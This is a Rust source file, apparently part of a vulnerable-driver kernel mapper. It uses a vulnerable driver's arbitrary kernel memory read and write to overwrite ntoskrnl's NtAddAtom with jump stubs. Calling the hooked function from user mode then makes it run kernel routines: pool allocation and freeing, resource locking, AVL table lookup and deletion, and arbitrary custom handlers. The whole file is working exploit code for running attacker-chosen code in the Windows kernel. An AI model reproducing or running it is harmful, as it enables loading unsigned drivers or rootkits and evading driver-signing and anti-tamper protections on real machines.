use libloading::Symbol;
use windows_sys::Win32::Foundation::TRUE;
use winkernl_rs::sys::{BOOLEAN, NTSTATUS, PERESOURCE, POOL_TYPE, PRTL_AVL_TABLE, PVOID};
use x86_64::VirtAddr;
use crate::DriverMap;
use crate::mapper::{FuncHook, HookMode, VulnDriverMap};
use crate::mapper::err::MapErr;


const FUNC_HOOK_NAME: &str = "NtAddAtom";
const MODULE_HOOK: &str = "ntoskrnl.exe";
const MODULE_HOOK_PATH: &str = r"C:\Windows\System32\ntoskrnl.exe";
pub const DLL_HOOK: &str = "ntdll.dll";

pub struct RsrcAcquired<'a, 'b, T: DriverMap> {
    pub mapper: &'a mut VulnDriverMap<'b, T>,
    pub rsrc: PERESOURCE
}

impl<'a, 'b, T: DriverMap> RsrcAcquired<'a, 'b, T> {
    pub fn new(mapper: &'a mut VulnDriverMap<'b, T>, rsrc: PERESOURCE) -> Result<Self, MapErr<T::E>> {
        mapper.raw_acquire_ressource_exclusive_lite(rsrc, TRUE as _)?;
        Ok(Self { mapper, rsrc })
    }
}


impl<'a, 'b, T: DriverMap> Drop for RsrcAcquired<'a, 'b, T> {
    fn drop(&mut self) {
        match self.mapper.raw_ex_release_ressource_lite(self.rsrc) {
            Ok(_) => (),
            Err(_) => panic!("Failed to release ressource")
        }
    }
}

impl<'a, T: DriverMap> VulnDriverMap<'a, T> {
    pub fn change_hook_on(&mut self, target: VirtAddr, hook_mod: HookMode) -> Result<(), MapErr<T::E>> {
        let victim_func;
        let original_bytes;
        if let Some(hook) = self.func_hook.take() {
            if hook.hook_mod == hook_mod {
                self.func_hook = Some(hook);
                return Ok(())
            }
            victim_func = hook.victim_func;
            original_bytes = hook.original_bytes;
        } else {
            let exported = self.get_func_addr(MODULE_HOOK, MODULE_HOOK_PATH, FUNC_HOOK_NAME)?;
            let mut orig = vec![0u8; 14];
            self.vuln_read_memory(exported, &mut orig)?;
            victim_func = exported;
            original_bytes = orig;
        }

        let next_insn = victim_func.as_u64() + 5;
        let rel = (target.as_u64() as i64) - (next_insn as i64);
        if let Ok(rel_32) = i32::try_from(rel) {
            let rel_bytes = rel_32.to_le_bytes();
            let mut new_bytes = [0u8; 5];
            new_bytes[0] = 0xE9;
            new_bytes[1..5].copy_from_slice(&rel_bytes);
            self.vuln_write_memory(victim_func, &new_bytes)?;
        } else {
            let mut new_bytes = [0u8; 14];
            new_bytes[0] = 0xFF;
            new_bytes[1] = 0x25;
            new_bytes[2] = 0x00;
            new_bytes[3] = 0x00;
            new_bytes[4] = 0x00;
            new_bytes[5] = 0x00;
            let target_bytes = target.as_u64().to_le_bytes();
            new_bytes[6..14].copy_from_slice(&target_bytes);
            self.vuln_write_memory(victim_func, &new_bytes)?;
        }
        self.func_hook = Some(FuncHook { victim_func, original_bytes, hook_mod });
        Ok(())
    }

    pub fn change_hook_on_ex_allocate_pool(&mut self) -> Result<(), MapErr<T::E>> {
        self.change_hook_on(self.ex_alloc_pool, HookMode::OnExAllocPool)
    }

    pub fn change_hook_on_free_pool(&mut self) -> Result<(), MapErr<T::E>> {
        self.change_hook_on(self.free_pool, HookMode::OnFreePool)
    }

    pub fn change_hook_on_custom_addr(&mut self, addr: VirtAddr) -> Result<(), MapErr<T::E>> {
        self.change_hook_on(addr, HookMode::OnCustomHandler)
    }

    pub fn change_hook_on_rtl_lookup_avl(&mut self) -> Result<(), MapErr<T::E>> {
        self.change_hook_on(self.rtl_lookup_elm_table_avl, HookMode::RtlLookupElementGenericTableAvl)
    }

    pub fn change_hook_on_rtl_delete_entry_avl(&mut self) -> Result<(), MapErr<T::E>> {
        self.change_hook_on(self.rtl_delete_elm_avl, HookMode::RtlDeleteElementGenericTableAvl)
    }

    pub fn change_hook_on_ex_acquire_ressource_lite(&mut self) -> Result<(), MapErr<T::E>> {
        self.change_hook_on(self.ex_acquire_resource_exclusive_lite, HookMode::ExAcquireResourceExclusiveLite)
    }

    pub fn change_hook_on_ex_release_ressource_lite(&mut self) -> Result<(), MapErr<T::E>> {
        self.change_hook_on(self.ex_release_resource_lite, HookMode::ExReleaseResourceLite)
    }

    pub fn raw_acquire_ressource_exclusive_lite(&mut self, rsrc: PERESOURCE, b: BOOLEAN) -> Result<(), MapErr<T::E>> {
        if !self.func_hook.as_ref().map(|f|f.hook_mod == HookMode::ExAcquireResourceExclusiveLite).unwrap_or(false) {
            self.change_hook_on_ex_acquire_ressource_lite()?;
        }
        unsafe {
            let ntopen: Symbol<extern "system" fn(PERESOURCE, BOOLEAN) -> BOOLEAN> = self.lib_hook.get(FUNC_HOOK_NAME).map_err(|_|MapErr::SymbolNotFound(FUNC_HOOK_NAME.into()))?;
            if ntopen(rsrc, b) == 0 {
                return Err(MapErr::ExAcquireError)
            }
        }
        Ok(())
    }

    pub fn raw_ex_release_ressource_lite(&mut self, rsrc: PERESOURCE) -> Result<(), MapErr<T::E>> {
        if !self.func_hook.as_ref().map(|f|f.hook_mod == HookMode::ExReleaseResourceLite).unwrap_or(false) {
            self.change_hook_on_ex_release_ressource_lite()?;
        }
        unsafe {
            let ntopen: Symbol<extern "system" fn(PERESOURCE)> = self.lib_hook.get(FUNC_HOOK_NAME).map_err(|_|MapErr::SymbolNotFound(FUNC_HOOK_NAME.into()))?;
            ntopen(rsrc);
        }
        Ok(())
    }
    pub fn raw_allocate_pool(&mut self, pool_type: POOL_TYPE, num_bytes: usize) -> Result<u64, MapErr<T::E>> {
        if !self.func_hook.as_ref().map(|f|f.hook_mod == HookMode::OnExAllocPool).unwrap_or(false) {
            self.change_hook_on_ex_allocate_pool()?;
        }
        unsafe {
            let ntopen: Symbol<extern "system" fn(POOL_TYPE, usize) -> u64> = self.lib_hook.get(FUNC_HOOK_NAME).map_err(|_|MapErr::SymbolNotFound(FUNC_HOOK_NAME.into()))?;
            let base = ntopen(pool_type, num_bytes);
            if base == 0 {
                return Err(MapErr::AllocationFailed);
            }
            Ok(base)
        }
    }

    pub fn free_pool(&mut self, base: u64) -> Result<(), MapErr<T::E>> {
        if !self.func_hook.as_ref().map(|f|f.hook_mod == HookMode::OnFreePool).unwrap_or(false) {
            self.change_hook_on_free_pool()?;
        }
        unsafe {
            let ntopen: Symbol<extern "system" fn(u64)> = self.lib_hook.get(FUNC_HOOK_NAME).map_err(|_|MapErr::SymbolNotFound(FUNC_HOOK_NAME.into()))?;
            ntopen(base);
        }
        Ok(())
    }

    pub fn call_custom_handler(&mut self, target_jmp: VirtAddr, rcx: u64, rdx: u64, r8: u64, r9: u64) -> Result<i32, MapErr<T::E>> {
        if self.func_hook.as_ref().is_none_or(|f| f.hook_mod != HookMode::OnCustomHandler) {
            self.change_hook_on_custom_addr(target_jmp)?;
        }
        unsafe {
            let ntopen: Symbol<extern "system" fn(rcx: u64, rdx: u64, r8: u64, r9: u64) -> NTSTATUS> = self.lib_hook.get(FUNC_HOOK_NAME).map_err(|_| MapErr::SymbolNotFound(FUNC_HOOK_NAME.into()))?;
            Ok(ntopen(rcx, rdx, r8, r9))
        }
    }

    pub fn call_rtl_lookup_elm<V>(&mut self, table: PRTL_AVL_TABLE, buf: &mut V) -> Result<*const V, MapErr<T::E>> {
        if self.func_hook.as_ref().is_none_or(|f| f.hook_mod != HookMode::RtlLookupElementGenericTableAvl) {
            self.change_hook_on_rtl_lookup_avl()?;
        }
        unsafe {
            let ntopen: Symbol<extern "system" fn(PRTL_AVL_TABLE, PVOID) -> PVOID> = self.lib_hook.get(FUNC_HOOK_NAME).map_err(|_| MapErr::SymbolNotFound(FUNC_HOOK_NAME.into()))?;
            let result = ntopen(table, buf as *mut V as _);
            Ok(result as *const V)
        }
    }


    pub fn call_rtl_delete_elm(&mut self, table: PRTL_AVL_TABLE, entry: PVOID) -> Result<bool, MapErr<T::E>> {
        if self.func_hook.as_ref().is_none_or(|f| f.hook_mod != HookMode::RtlDeleteElementGenericTableAvl) {
            self.change_hook_on_rtl_delete_entry_avl()?;
        }
        unsafe {
            let ntopen: Symbol<extern "system" fn(PRTL_AVL_TABLE, PVOID) -> BOOLEAN> = self.lib_hook.get(FUNC_HOOK_NAME).map_err(|_| MapErr::SymbolNotFound(FUNC_HOOK_NAME.into()))?;
            let result = ntopen(table, entry);
            Ok(result != 0)
        }
    }
}